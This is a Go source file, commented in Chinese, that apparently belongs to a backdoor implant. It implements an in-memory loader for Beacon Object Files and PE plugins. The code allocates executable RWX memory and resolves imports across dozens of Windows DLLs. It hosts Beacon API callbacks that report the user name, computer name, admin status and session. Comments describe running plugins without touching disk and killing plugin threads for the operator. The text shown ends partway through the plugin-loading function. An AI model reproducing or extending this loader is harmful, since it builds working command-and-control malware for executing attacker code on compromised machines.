//go:build windows && amd64

package main

// 本文件是 Windows/amd64 上的插件运行器：BOF（COFF 内存加载）与 PE（bof-pe 内存
// 映射），以及两者共用的 Beacon API 宿主。
//
// 依据：
//   - sdk/spec/beacon-development.md §3.3（bof/pe 五段、内存加载、不落盘）
//   - sdk/bof 包（本模块 internal/bof 是其逐字节副本）：COFF/PE 解析、映像布局、
//     符号绑定、重定位、Beacon Data/Format/Output helper 都已就绪，本文件只补
//     Windows 侧的「内存 + 符号 + ABI」胶水。
//
// ABI 说明：BOF 与 bof-pe 插件是 C 代码，它们通过函数指针调用宿主提供的
// Beacon API；宿主 -> 插件的调用用 syscall.SyscallN（Windows x64 ABI），
// 插件 -> 宿主的回调用 syscall.NewCallback 生成。回调只能是包级函数（闭包不会
// 携带上下文），因此宿主用 activeHost 这个包级指针标识「当前正在跑的那条任务」——
// 后门一次只跑一条任务，回调并发只可能来自插件自己开的线程。
//
// 已知限制：不提供 Beacon API 全部语义（令牌操作 / 派生进程 / 注入 / 输出回读），
// 未实现的符号会让插件加载阶段得到可读错误，而不是静默失败。

import (
	"encoding/binary"
	"fmt"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"

	"xuantong/tcpbeacon/internal/bof"
)

// Win32 常量。
const (
	memCommit  = 0x1000
	memReserve = 0x2000
	pageRWX    = 0x40
	pageRW     = 0x04
	// maxCallbackArgs 是 NewCallback 允许的最大参数个数内的自限值。
	maxCallbackArgs = 8
	// cchUserName / cchComputerName 是缓冲区缺省长度。
	cchUserName     = 256
	cchComputerName = 256
)

// 系统过程地址。
//
// 全部用 Find() 预先解析成裸地址（而不是 LazyProc.Call）：Call 在符号缺失时
// 会 panic，而这里的调用点大多在「C 代码回调进 Go」的路径上——那样的 panic
// 无法跨 C 边界恢复，会直接带走进程。解析失败一律返回 0，由调用方降级。
// 注意 GetUserNameA 在 advapi32.dll（不是 kernel32）。
var (
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	advapi32 = syscall.NewLazyDLL("advapi32.dll")
	shell32  = syscall.NewLazyDLL("shell32.dll")

	procVirtualAlloc = procAddr(kernel32, "VirtualAlloc")
	procVirtualFree  = procAddr(kernel32, "VirtualFree")
	procLoadLibraryA = procAddr(kernel32, "LoadLibraryA")
	procGetProcAddr  = procAddr(kernel32, "GetProcAddress")
	// procGetCurrentThread / procTerminateThread / procDuplicateHandle /
	// procGetCurrentProcess 用于 0xAB 的 kill 语义（规范 §3.5「会话过期 +
	// 尽力 TerminateThread（真实线程句柄）」）。
	//
	// 关键点：GetCurrentThread 返回的是**伪句柄**（固定值 -2），只在**调用它
	// 的那个线程**上有意义。从别的线程拿它去调 TerminateThread，Windows 会
	// 把它解释成「当前线程」——也就是 kill 处理器的线程自己：那会让处理器在
	// 还没来得及回报结果前就被杀掉，操作员永远看不到 kill 的回执。
	//
	// 因此必须用 DuplicateHandle 把伪句柄复制成一个**真实句柄**，才能跨线程
	// 使用。
	procGetCurrentThread   = procAddr(kernel32, "GetCurrentThread")
	procTerminateThread    = procAddr(kernel32, "TerminateThread")
	procDuplicateHandle    = procAddr(kernel32, "DuplicateHandle")
	procGetCurrentProcess  = procAddr(kernel32, "GetCurrentProcess")
	procCloseHandle        = procAddr(kernel32, "CloseHandle")
	procGetCurrentThreadID = procAddr(kernel32, "GetCurrentThreadId")
	procGetUserNameA       = procAddr(advapi32, "GetUserNameA")
	procGetComputerN       = procAddr(kernel32, "GetComputerNameA")
	procGetCurrentID       = procAddr(kernel32, "GetCurrentProcessId")
	procPIDToSession       = procAddr(kernel32, "ProcessIdToSessionId")
	procMultiToWide        = procAddr(kernel32, "MultiByteToWideChar")
	procIsUserAnAdmin      = procAddr(shell32, "IsUserAnAdmin")
)

// procAddr 解析一个过程地址；缺失返回 0（调用方按「不可用」降级）。
func procAddr(dll *syscall.LazyDLL, name string) uintptr {
	p := dll.NewProc(name)
	if err := p.Find(); err != nil {
		return 0
	}
	return p.Addr()
}

// call1/2/3 是 syscall.SyscallN 的安全包装：地址为 0 时直接返回 0。
func call1(addr, a1 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1)
	return r
}

func call2(addr, a1, a2 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2)
	return r
}

func call3(addr, a1, a2, a3 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2, a3)
	return r
}

func call4(addr, a1, a2, a3, a4 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2, a3, a4)
	return r
}

func call5(addr, a1, a2, a3, a4, a5 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2, a3, a4, a5)
	return r
}

func call7(addr, a1, a2, a3, a4, a5, a6, a7 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2, a3, a4, a5, a6, a7)
	return r
}

func call6(addr, a1, a2, a3, a4, a5, a6 uintptr) uintptr {
	if addr == 0 {
		return 0
	}
	r, _, _ := syscall.SyscallN(addr, a1, a2, a3, a4, a5, a6)
	return r
}

// activeHost 是当前执行上下文里的 Beacon API 宿主（回调通过它取输出缓冲）。
var activeHost atomic.Pointer[beaconHost]

// pluginSlot 是「单会话位」：同一时刻只允许一个 bof/pe 插件在进程内执行。
//
// 语义与平台一致（sdk/spec/beacon-development.md §3.5）：Windows BOF/PE 共用一个
// 会话位，被长跑插件占用时新任务必须立即回报，而不是排队等它结束。
var pluginSlot atomic.Bool

// firstLine 取异常文本的首行（Go 的 panic 文本后面跟着完整栈，写进任务结果太长）。
func firstLine(s string) string {
	if i := indexByte(s, '\n'); i >= 0 {
		return s[:i]
	}
	return s
}

// runNative 在独立 goroutine 里调用插件入口，并实施单会话位与超时护栏。
//
// 返回 (输出, 是否仍在运行, 错误)。仍在运行时调用方不得回收镜像。
func runNative(entry, argsPtr, argsLen uintptr, h *beaconHost, base uintptr, total uintptr) (string, bool, error) {
	if !pluginSlot.CompareAndSwap(false, true) {
		freeMemory(base)
		return "", false, fmt.Errorf("另一个 bof/pe 插件仍在执行（单会话位），本次任务未执行")
	}
	activeHost.Store(h)
	done := make(chan struct{})
	// panicText 承接插件触发的异常。
	//
	// Windows 上的访问违例会被 Go 运行时转成 panic（"Exception 0xc0000005…"），
	// 因此在**同一个 goroutine** 里 recover 就能把它变回一条业务失败，而不是
	// 带走进程。这也让 BOF 路径对「插件访问未初始化内存」这类错误变得可控。
	var panicText string
	go func() {
		defer func() {
			if p := recover(); p != nil {
				panicText = fmt.Sprintf("%v", p)
			}
			close(done)
		}()
		_, _, _ = syscall.SyscallN(entry, argsPtr, argsLen)
	}()
	select {
	case <-done:
		activeHost.Store(nil)
		pluginSlot.Store(false)
		out := h.out.String()
		freeMemory(base)
		if panicText != "" {
			return out, false, fmt.Errorf("插件执行触发异常（多为 CRT/TLS 未初始化的访问违例）：%s",
				firstLine(panicText))
		}
		return out, false, nil
	case <-time.After(pluginRunTimeout):
		// 镜像与会话位都保留：插件可能仍在写内存、仍会回调宿主。
		out := h.out.String()
		return out + fmt.Sprintf("\n[插件超时：已等待 %s，插件仍在运行；本次先回报已收集的输出]", pluginRunTimeout), true, nil
	}
}

// winMemory 是 bof.Memory 的 Windows 实现：直接读写 VirtualAlloc 出来的映像。
type winMemory struct {
	base uintptr
	size uintptr
}

// Base 返回映像基址。
func (m winMemory) Base() uintptr { return m.base }

// Read 从映像里读 n 字节（返回副本）。
func (m winMemory) Read(addr uintptr, n int) []byte {
	if n <= 0 {
		return nil
	}
	out := make([]byte, n)
	copy(out, unsafe.Slice((*byte)(unsafe.Pointer(addr)), n))
	return out
}

// Write 往映像里写字节。
func (m winMemory) Write(addr uintptr, b []byte) {
	if len(b) == 0 {
		return
	}
	copy(unsafe.Slice((*byte)(unsafe.Pointer(addr)), len(b)), b)
}

// virtualAlloc 分配 RWX 内存（失败返回错误）。
func virtualAlloc(size uintptr) (uintptr, error) {
	return allocBuffer(size, pageRWX)
}

// allocBuffer 按指定页属性分配内存（失败返回错误）。
//
// 与 virtualAlloc 分开：插件映像必须 RWX（代码要执行），而加载器内建的
// 数据符号（__security_cookie / _fltused）只需要 RW——给它可执行权限是
// 白白扩大攻击面。
func allocBuffer(size uintptr, protect uintptr) (uintptr, error) {
	if size == 0 {
		return 0, fmt.Errorf("分配长度为 0")
	}
	addr := call4(procVirtualAlloc, 0, size, memCommit|memReserve, protect)
	if addr == 0 {
		return 0, fmt.Errorf("VirtualAlloc(%d) 失败", size)
	}
	return addr, nil
}

// systemDLLs 是**裸符号**（不带 "DLL$函数" 前缀）的搜索顺序。
//
// 为什么必须是一张长表而不是只搜 msvcrt/kernel32：BOF 编译时若没写 DLL 限定
// （Cobalt Strike 的 `__imp_MessageBoxW`、裸 `strlen` 就是这种），符号只带
// 导出名，模块信息在链接期已丢失。只搜两个 DLL 会让 user32/winhttp/crypt32
// 等常见依赖全部解析失败——插件加载阶段直接报「未解析符号」，看起来像后门
// 不支持，实际是搜索面太窄。顺序把最常见依赖放前面，未命中的 (dll,名) 组合
// 会进缓存，重复探测不重复开销。
var systemDLLs = []string{
	"kernel32.dll", "ntdll.dll", "advapi32.dll", "user32.dll",
	"ws2_32.dll", "wininet.dll", "winhttp.dll", "shell32.dll",
	"shlwapi.dll", "ole32.dll", "oleaut32.dll", "gdi32.dll",
	"psapi.dll", "iphlpapi.dll", "bcrypt.dll", "crypt32.dll",
	"secur32.dll", "netapi32.dll", "wldap32.dll", "msvcrt.dll",
	"ucrtbase.dll", "version.dll", "userenv.dll", "wtsapi32.dll",
	"dbghelp.dll", "rpcrt4.dll", "setupapi.dll", "comctl32.dll",
	"comdlg32.dll", "mpr.dll", "sspicli.dll", "powrprof.dll",
}

// crtAliases 是 CRT 导出名的同义写法。
//
// MSVC 的 msvcrt.dll 导出的是下划线前缀形式（`_snprintf`），而 MinGW/Clang
// 生成的 COFF 里常写不带下划线的现代名（`snprintf`）。两者指向同一实现，
// 但 `GetProcAddress("snprintf")` 在 msvcrt 上会失败。别名表把这两种写法
// 互相兜底，避免「符号明明存在却报找不到」。
var crtAliases = map[string][]string{
	"snprintf":  {"_snprintf", "snprintf"},
	"_snprintf": {"_snprintf", "snprintf"},
	"stricmp":   {"_stricmp", "stricmp"},
	"_stricmp":  {"_stricmp", "stricmp"},
	"strnicmp":  {"_strnicmp", "strnicmp"},
	"_strnicmp": {"_strnicmp", "strnicmp"},
	"time":      {"time", "_time64"},
	"_time64":   {"_time64", "time"},
	"strdup":    {"_strdup", "strdup"},
	"_strdup":   {"_strdup", "strdup"},
}

// 内建符号缓存的互斥量与地址（加载器自己补齐，不属于任何系统 DLL）。
var (
	builtinMu      sync.Mutex
	securityCookie uintptr
	fltusedAddr    uintptr
)

// bofResolver 把符号名解析成地址：先查宿主提供的 Beacon API，再按
// "DLL$函数" 前缀走 LoadLibrary/GetProcAddress，最后在系统 DLL 里按
// systemDLLs 顺序扫描（含 CRT 别名与加载器内建符号）。
type bofResolver struct {
	host *beaconHost
	dll  map[string]uintptr
	fn   map[string]uintptr
}

// newResolver 构造解析器（缓存为空）。
func newResolver(h *beaconHost) *bofResolver {
	return &bofResolver{host: h, dll: map[string]uintptr{}, fn: map[string]uintptr{}}
}

// Resolve 实现 bof.Resolver。
func (r *bofResolver) Resolve(name string) (uintptr, error) {
	if name == "" {
		return 0, fmt.Errorf("空符号名")
	}
	if addr, ok := r.host.apiAddr(name); ok {
		return addr, nil
	}
	// 加载器内建符号：这些名在系统 DLL 里不存在，必须自己造。
	switch name {
	case "__security_cookie":
		return ensureSecurityCookie(), nil
	case "_fltused", "__fltused":
		return ensureFltused(), nil
	case "__security_check_cookie":
		if addr := procAddr(kernel32, "__security_check_cookie"); addr != 0 {
			return addr, nil
		}
		if addr := procAddr(advapi32, "__security_check_cookie"); addr != 0 {
			return addr, nil
		}
	}
	if isLoaderAPIName(name) {
		// Beacon* / toWideChar 只可能由宿主提供：没命中说明本后门版本旧，
		// 报「需重新编译部署」而不是误导性的「系统 DLL 里没有」。
		return 0, fmt.Errorf("后门加载器未提供 %s，旧版后门需重新编译部署", name)
	}
	if isChkstk(name) {
		for _, dll := range []string{"ntdll.dll", "kernel32.dll"} {
			for _, n := range []string{"_chkstk", "__chkstk", "chkstk"} {
				if addr, err := r.proc(dll, n); err == nil {
					return addr, nil
				}
			}
		}
		return 0, fmt.Errorf("找不到栈探测函数 _chkstk")
	}
	if name == "__C_specific_handler" {
		for _, dll := range []string{"ntdll.dll", "kernel32.dll"} {
			if addr, err := r.proc(dll, name); err == nil {
				return addr, nil
			}
		}
	}
	if i := indexByte(name, '$'); i > 0 {
		dllName, fnName := name[:i], name[i+1:]
		dll, ok := dllNameFor(dllName)
		if !ok {
			return 0, fmt.Errorf("未知 DLL 前缀 %q", dllName)
		}
		return r.proc(dll, fnName)
	}
	// 裸符号：先按别名表尝试，再原样按 systemDLLs 顺序扫描。
	for _, alias := range aliasesFor(name) {
		if addr, err := r.acrossDLLs(alias); err == nil {
			return addr, nil
		}
	}
	if addr, err := r.acrossDLLs(name); err == nil {
		return addr, nil
	}
	return 0, fmt.Errorf("未解析符号 %q（宿主未提供该 Beacon API，且系统 DLL 中不存在）", name)
}

// isLoaderAPIName 判断符号是否属于加载器自有命名空间（Beacon API 与 toWideChar）。
func isLoaderAPIName(name string) bool {
	return strings.HasPrefix(name, "Beacon") || name == "toWideChar"
}

// isChkstk 判断是否为栈探测函数（编译器为大型栈帧生成的调用）。
func isChkstk(name string) bool {
	switch name {
	case "__chkstk", "_chkstk", "__chkstk_ms", "___chkstk_ms":
		return true
	}
	return false
}

// aliasesFor 返回符号的别名候选（无别名时返回自身）。
func aliasesFor(name string) []string {
	if a, ok := crtAliases[name]; ok {
		return a
	}
	return []string{name}
}

// acrossDLLs 按 systemDLLs 顺序找符号；全部未命中时返回最后一次错误。
func (r *bofResolver) acrossDLLs(fnName string) (uintptr, error) {
	var last error
	for _, dll := range systemDLLs {
		addr, err := r.proc(dll, fnName)
		if err == nil {
			return addr, nil
		}
		last = err
	}
	if last == nil {
		last = fmt.Errorf("未找到")
	}
	return 0, last
}

// ensureSecurityCookie 造一个 __security_cookie（/GS 的栈 cookie 全局）。
//
// 真实 cookie 由 CRT 初始化时随机化；BOF 加载器不跑 CRT 初始化，因此给一个
// 固定值即可满足「非零」这一唯一被检查的性质（cookie 的作用是检测溢出，
// 而非提供密码学随机性）。
func ensureSecurityCookie() uintptr {
	builtinMu.Lock()
	defer builtinMu.Unlock()
	if securityCookie != 0 {
		return securityCookie
	}
	p, err := allocBuffer(8, pageRW)
	if err != nil {
		return 0
	}
	buf := make([]byte, 8)
	binary.LittleEndian.PutUint64(buf, 0x123456789abcdef0)
	winMemory{base: p, size: 8}.Write(p, buf)
	securityCookie = p
	return p
}

// ensureFltused 造一个 _fltused（标记「用了浮点」）。
//
// MSVC 用它的存在与否决定是否链接浮点支持例程；BOF 作为 COFF 单独加载时
// 无法依赖该链接期机制，给一个可读写的非零位置即可。
func ensureFltused() uintptr {
	builtinMu.Lock()
	defer builtinMu.Unlock()
	if fltusedAddr != 0 {
		return fltusedAddr
	}
	p, err := allocBuffer(4, pageRW)
	if err != nil {
		return 0
	}
	winMemory{base: p, size: 4}.Write(p, []byte{1, 0, 0, 0})
	fltusedAddr = p
	return p
}

// proc 按 (dll, 函数名) 解析地址，带缓存。
func (r *bofResolver) proc(dllName, fnName string) (uintptr, error) {
	key := dllName + "!" + fnName
	if addr, ok := r.fn[key]; ok {
		return addr, nil
	}
	module, ok := r.dll[dllName]
	if !ok {
		namePtr, err := syscall.BytePtrFromString(dllName)
		if err != nil {
			return 0, err
		}
		addr := call1(procLoadLibraryA, uintptr(unsafe.Pointer(namePtr)))
		if addr == 0 {
			return 0, fmt.Errorf("加载 %s 失败", dllName)
		}
		r.dll[dllName] = addr
		module = addr
	}
	fnPtr, err := syscall.BytePtrFromString(fnName)
	if err != nil {
		return 0, err
	}
	addr := call2(procGetProcAddr, module, uintptr(unsafe.Pointer(fnPtr)))
	if addr == 0 {
		return 0, fmt.Errorf("%s 不含函数 %s", dllName, fnName)
	}
	r.fn[key] = addr
	return addr, nil
}

// dllNameFor 把 BOF 的 DLL 前缀映射成真实 DLL 文件名。
func dllNameFor(prefix string) (string, bool) {
	switch upper(prefix) {
	case "KERNEL32":
		return "kernel32.dll", true
	case "MSVCRT":
		return "msvcrt.dll", true
	case "ADVAPI32":
		return "advapi32.dll", true
	case "USER32":
		return "user32.dll", true
	case "SHELL32":
		return "shell32.dll", true
	case "WS2_32":
		return "ws2_32.dll", true
	case "NTDLL":
		return "ntdll.dll", true
	case "OLE32":
		return "ole32.dll", true
	case "OLEAUT32":
		return "oleaut32.dll", true
	case "WININET":
		return "wininet.dll", true
	case "WINHTTP":
		return "winhttp.dll", true
	case "GDI32":
		return "gdi32.dll", true
	case "PSAPI":
		return "psapi.dll", true
	case "VERSION":
		return "version.dll", true
	case "IPHLPAPI":
		return "iphlpapi.dll", true
	case "CRYPT32":
		return "crypt32.dll", true
	case "BCRYPT":
		return "bcrypt.dll", true
	case "SHLWAPI":
		return "shlwapi.dll", true
	case "WINTRUST":
		return "wintrust.dll", true
	case "NETAPI32":
		return "netapi32.dll", true
	case "SECUR32":
		return "secur32.dll", true
	}
	return "", false
}

// beaconHost 是一条任务执行期间的 Beacon API 宿主。
type beaconHost struct {
	out *bof.Output
	// api 是 Beacon API 名字 → 回调地址。
	api map[string]uintptr
	// keep 持有回调地址，防止被 GC 回收（NewCallback 的返回值是裸地址）。
	keep []uintptr
}

// newBeaconHost 构造宿主并注册全部 Beacon API 回调。
func newBeaconHost() *beaconHost {
	h := &beaconHost{out: &bof.Output{}, api: map[string]uintptr{}}
	h.register("BeaconDataParse", apiDataParse)
	h.register("BeaconDataInt", apiDataInt)
	h.register("BeaconDataShort", apiDataShort)
	h.register("BeaconDataLength", apiDataLength)
	h.register("BeaconDataPtr", apiDataPtr)
	h.register("BeaconDataExtract", apiDataExtract)
	h.register("BeaconFormatAlloc", apiFormatAlloc)
	h.register("BeaconFormatReset", apiFormatReset)
	h.register("BeaconFormatFree", apiFormatFree)
	h.register("BeaconFormatAppend", apiFormatAppend)
	h.register("BeaconFormatPrintf", apiFormatPrintf)
	h.register("BeaconFormatToString", apiFormatToString)
	h.register("BeaconFormatInt", apiFormatInt)
	h.register("BeaconOutput", apiOutput)
	h.register("BeaconPrintf", apiPrintf)
	h.register("BeaconIsAdmin", apiIsAdmin)
	h.register("BeaconGetUserName", apiGetUserName)
	h.register("BeaconGetComputerName", apiGetComputerName)
	h.register("BeaconGetProcessId", apiGetProcessID)
	h.register("BeaconGetSessionId", apiGetSessionID)
	h.register("BeaconGetNamedPipeName", apiNamedPipeName)
	h.register("BeaconRegisterCallback", apiRegisterCallback)
	h.register("BeaconUnregisterCallback", apiUnregisterCallback)
	h.register("toWideChar", apiToWideChar)
	return h
}

// register 注册一个回调并把地址留在一个稳定表里。
func (h *beaconHost) register(name string, fn interface{}) {
	addr := syscall.NewCallback(fn)
	h.api[name] = addr
	h.keep = append(h.keep, addr)
}

// apiAddr 查 Beacon API 地址。
func (h *beaconHost) apiAddr(name string) (uintptr, bool) {
	if h == nil {
		return 0, false
	}
	addr, ok := h.api[name]
	return addr, ok
}

// ---------- Beacon API 回调实现 ----------
//
// 每个回调都必须能安全处理 nil 宿主（activeHost 未设置时直接返回 0）。

// host 取当前宿主（可能为 nil）。
func host() *beaconHost { return activeHost.Load() }

func apiDataParse(p, buf, size uintptr) uintptr {
	bof.DataParse(asPointer(p), buf, int32(size))
	return 0
}

func apiDataInt(p uintptr) uintptr { return uintptr(uint32(bof.DataInt(asPointer(p)))) }

func apiDataShort(p uintptr) uintptr { return uintptr(uint16(bof.DataShort(asPointer(p)))) }

func apiDataLength(p uintptr) uintptr { return uintptr(uint32(bof.DataLength(asPointer(p)))) }

func apiDataPtr(p, size uintptr) uintptr { return bof.DataPtr(asPointer(p), int32(size)) }

func apiDataExtract(p, outLen uintptr) uintptr {
	ptr, n := bof.DataExtract(asPointer(p))
	if outLen != 0 {
		*(*int32)(asPointer(outLen)) = n
	}
	return ptr
}

// formatp 的内存布局（与 beacon.h 一致）：
//
//	typedef struct { char *original; char *buffer; int length; int size; } formatp;
const (
	formatpOriginal = 0
	formatpBuffer   = 8
	formatpLength   = 16
	formatpSize     = 20
	formatpBytes    = 24
)

func apiFormatAlloc(p, maxSize uintptr) uintptr {
	if p == 0 {
		return 0
	}
	size := int32(maxSize)
	if size <= 0 {
		size = 8192
	}
	buf, err := virtualAlloc(uintptr(size))
	if err != nil {
		return 0
	}
	fp := asPointer(p)
	*(*uintptr)(fp) = buf
	*(*uintptr)(unsafe.Add(fp, formatpBuffer)) = buf
	*(*int32)(unsafe.Add(fp, formatpLength)) = 0
	*(*int32)(unsafe.Add(fp, formatpSize)) = size
	return 0
}

func apiFormatReset(p uintptr) uintptr {
	if p == 0 {
		return 0
	}
	fp := asPointer(p)
	*(*int32)(unsafe.Add(fp, formatpLength)) = 0
	return 0
}

func apiFormatFree(p uintptr) uintptr {
	if p == 0 {
		return 0
	}
	fp := asPointer(p)
	if buf := *(*uintptr)(fp); buf != 0 {
		_ = call3(procVirtualFree, buf, 0, 0x8000 /* MEM_RELEASE */)
	}
	*(*uintptr)(fp) = 0
	*(*uintptr)(unsafe.Add(fp, formatpBuffer)) = 0
	*(*int32)(unsafe.Add(fp, formatpLength)) = 0
	*(*int32)(unsafe.Add(fp, formatpSize)) = 0
	return 0
}

func apiFormatAppend(p, data, length uintptr) uintptr {
	if p == 0 || data == 0 {
		return 0
	}
	n := int(int32(length))
	if n <= 0 {
		return 0
	}
	appendFormat(p, unsafe.Slice((*byte)(asPointer(data)), n))
	return 0
}

func apiFormatPrintf(p, format, a1, a2, a3, a4, a5, a6 uintptr) uintptr {
	if p == 0 || format == 0 {
		return 0
	}
	text := formatText(format, [maxCallbackArgs]uintptr{a1, a2, a3, a4, a5, a6})
	appendFormat(p, []byte(text))
	return 0
}

// appendFormat 按 formatp 的剩余空间追加字节。
func appendFormat(p uintptr, data []byte) {
	if p == 0 || len(data) == 0 {
		return
	}
	fp := asPointer(p)
	buf := *(*uintptr)(unsafe.Add(fp, formatpBuffer))
	size := *(*int32)(unsafe.Add(fp, formatpSize))
	cur := *(*int32)(unsafe.Add(fp, formatpLength))
	if buf == 0 || cur < 0 || cur >= size {
		return
	}
	room := int(size - cur)
	if len(data) > room {
		data = data[:room]
	}
	copy(unsafe.Slice((*byte)(unsafe.Pointer(buf+uintptr(cur))), len(data)), data)
	*(*int32)(unsafe.Add(fp, formatpLength)) = cur + int32(len(data))
}

func apiFormatToString(p, sizeOut uintptr) uintptr {
	if p == 0 {
		return 0
	}
	fp := asPointer(p)
	n := *(*int32)(unsafe.Add(fp, formatpLength))
	if sizeOut != 0 {
		*(*int32)(asPointer(sizeOut)) = n
	}
	return *(*uintptr)(unsafe.Add(fp, formatpBuffer))
}

func apiFormatInt(p, value uintptr) uintptr {
	if p == 0 {
		return 0
	}
	text := fmt.Sprintf("%d", int32(value))
	appendFormat(p, []byte(text))
	return 0
}

func apiOutput(kind, data, length uintptr) uintptr {
	h := host()
	if h == nil || data == 0 {
		return 0
	}
	n := int(int32(length))
	if n < 0 {
		return 0
	}
	if dispatchCallback(kind, data, n) {
		return 0
	}
	h.out.Add(int32(kind), unsafe.Slice((*byte)(asPointer(data)), n))
	return 0
}

func apiPrintf(kind, format, a1, a2, a3, a4, a5, a6 uintptr) uintptr {
	h := host()
	if h == nil || format == 0 {
		return 0
	}
	text := formatText(format, [maxCallbackArgs]uintptr{a1, a2, a3, a4, a5, a6})
	bytes := []byte(text)
	if len(bytes) > 0 && dispatchCallback(kind, uintptr(unsafe.Pointer(&bytes[0])), len(bytes)) {
		return 0
	}
	h.out.Add(int32(kind), bytes)
	return 0
}

// formatText 用 bof.FormatPrintf 渲染 BOF 传进来的 C 格式串与可变参数。
func formatText(format uintptr, args [maxCallbackArgs]uintptr) string {
	fmtStr := cString(format)
	if fmtStr == "" {
		return ""
	}
	list := make([]uintptr, 0, len(args))
	for _, a := range args {
		list = append(list, a)
	}
	return bof.FormatPrintf(fmtStr, list, readCStringAt, readWStringAt)
}

func apiIsAdmin() uintptr {
	return call1(procIsUserAnAdmin, 0)
}

func apiGetUserName(name, length uintptr) uintptr {
	if name == 0 || length == 0 {
		return 0
	}
	n := uint32(int32(length))
	return call2(procGetUserNameA, name, uintptr(unsafe.Pointer(&n)))
}

func apiGetComputerName(name, length uintptr) uintptr {
	if name == 0 || length == 0 {
		return 0
	}
	n := uint32(int32(length))
	return call2(procGetComputerN, name, uintptr(unsafe.Pointer(&n)))
}

func apiGetProcessID() uintptr {
	return call1(procGetCurrentID, 0)
}

func apiGetSessionID() uintptr {
	pid := call1(procGetCurrentID, 0)
	var sid uint32
	if call2(procPIDToSession, pid, uintptr(unsafe.Pointer(&sid))) == 0 {
		return 0
	}
	return uintptr(sid)
}

// apiNamedPipeName 对应 BeaconGetNamedPipeName(buf, len)。
//
// 命名管道属于横向 SMB 叶子的会话载体；本后门是直连 TCP 通道，没有也不应该
// 伪造一个不存在的管道，因此如实返回 FALSE —— 插件会打印
// 「(direct beacon, no lateral pipe)」。
func apiNamedPipeName(_, _ uintptr) uintptr { return 0 }

// bofCallback 是插件注册的一个输出拦截回调。
//
// 语义（与插件头文件一致）：按回调类型注册后，该类型的 BeaconOutput/BeaconPrintf
// 不再进入任务结果，而是同步调用 fn(type, data, len, context)，回调在调用线程上
// 执行，不能阻塞太久。
type bofCallback struct {
	fn  uintptr
	ctx uintptr
}

var bofCallbacks = map[uintptr]*bofCallback{}

func apiRegisterCallback(kind, fn, ctx uintptr) uintptr {
	if fn == 0 {
		return 0
	}
	bofCallbacks[kind] = &bofCallback{fn: fn, ctx: ctx}
	return 1
}

func apiUnregisterCallback(kind, fn, _ uintptr) uintptr {
	cb, ok := bofCallbacks[kind]
	if !ok || (fn != 0 && cb.fn != fn) {
		return 0
	}
	delete(bofCallbacks, kind)
	return 1
}

// dispatchCallback 在已注册回调时同步调用它，返回是否已拦截。
func dispatchCallback(kind uintptr, data uintptr, length int) bool {
	cb, ok := bofCallbacks[kind]
	if !ok || cb.fn == 0 {
		return false
	}
	_, _, _ = syscall.SyscallN(cb.fn, kind, data, uintptr(length), cb.ctx)
	return true
}

// wideBuffer 是 toWideChar 的进程级缓冲（插件通常只读它）。
var wideBuffer []uint16

func apiToWideChar(src, dst, capUnits uintptr) uintptr {
	if src == 0 || dst == 0 || capUnits == 0 {
		return 0
	}
	buf := []byte(cString(src)) // 含结尾 NUL（cString 已截断到 NUL，这里补回）
	buf = append(buf, 0)
	n := call6(procMultiToWide, 0 /*CP_ACP*/, 0, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), dst, capUnits)
	if n == 0 {
		return 0
	}
	return 1
}

// ---------- 内存/字符串工具 ----------

// asPointer 把地址转成指针（跨包边界用它，避免到处写 unsafe.Pointer(addr)）。
func asPointer(addr uintptr) unsafe.Pointer { return unsafe.Pointer(addr) }

// cString 读取以 NUL 结尾的 ASCII/UTF-8 字符串。
func cString(addr uintptr) string {
	if addr == 0 {
		return ""
	}
	var out []byte
	for i := uintptr(0); i < 1<<20; i++ {
		b := *(*byte)(asPointer(addr + i))
		if b == 0 {
			break
		}
		out = append(out, b)
	}
	return string(out)
}

// readCStringAt 供 bof.FormatPrintf 读取窄字符串（%s）。
func readCStringAt(addr uintptr, max int) string {
	if addr == 0 || max <= 0 {
		return ""
	}
	out := make([]byte, 0, max)
	for i := 0; i < max; i++ {
		b := *(*byte)(asPointer(addr + uintptr(i)))
		if b == 0 {
			break
		}
		out = append(out, b)
	}
	return string(out)
}

// readWStringAt 供 bof.FormatPrintf 读取宽字符串（%S / %ls）。
func readWStringAt(addr uintptr, max int) string {
	if addr == 0 || max <= 0 {
		return ""
	}
	units := make([]uint16, 0, max)
	for i := 0; i < max; i++ {
		u := *(*uint16)(asPointer(addr + uintptr(i*2)))
		if u == 0 {
			break
		}
		units = append(units, u)
	}
	return syscall.UTF16ToString(units)
}

// indexByte 是 strings.IndexByte 的本地版本（避免为了一个调用引入 strings）。
func indexByte(s string, c byte) int {
	for i := 0; i < len(s); i++ {
		if s[i] == c {
			return i
		}
	}
	return -1
}

// upper 把 ASCII 字母转大写。
func upper(s string) string {
	out := []byte(s)
	for i, b := range out {
		if b >= 'a' && b <= 'z' {
			out[i] = b - 'a' + 'A'
		}
	}
	return string(out)
}

// runBOFPlugin 在进程内加载并调用 COFF 对象。
func runBOFPlugin(obj []byte, entry string, args []byte) (string, error) {
	if err := bof.CheckHeader(obj); err != nil {
		return "", fmt.Errorf("COFF 校验失败：%w", err)
	}
	f, err := bof.Parse(obj)
	if err != nil {
		return "", fmt.Errorf("COFF 解析失败：%w", err)
	}
	entrySym, err := f.FindEntry(entry)
	if err != nil {
		return "", fmt.Errorf("找不到 BOF 入口 %q：%w", entry, err)
	}
	layout, err := bof.PlanLayout(f)
	if err != nil {
		return "", fmt.Errorf("规划映像布局失败：%w", err)
	}
	// 参数区跟在映像后面，保证插件拿到的是原生内存指针。
	total := layout.ImageSize + uintptr(len(args)) + 64
	base, err := virtualAlloc(total)
	if err != nil {
		return "", err
	}
	layout.PlanWithBase(base)
	mem := winMemory{base: base, size: total}
	if err := bof.CopySections(layout, mem); err != nil {
		freeMemory(base)
		return "", fmt.Errorf("拷贝节失败：%w", err)
	}

	h := newBeaconHost()
	activeHost.Store(h)
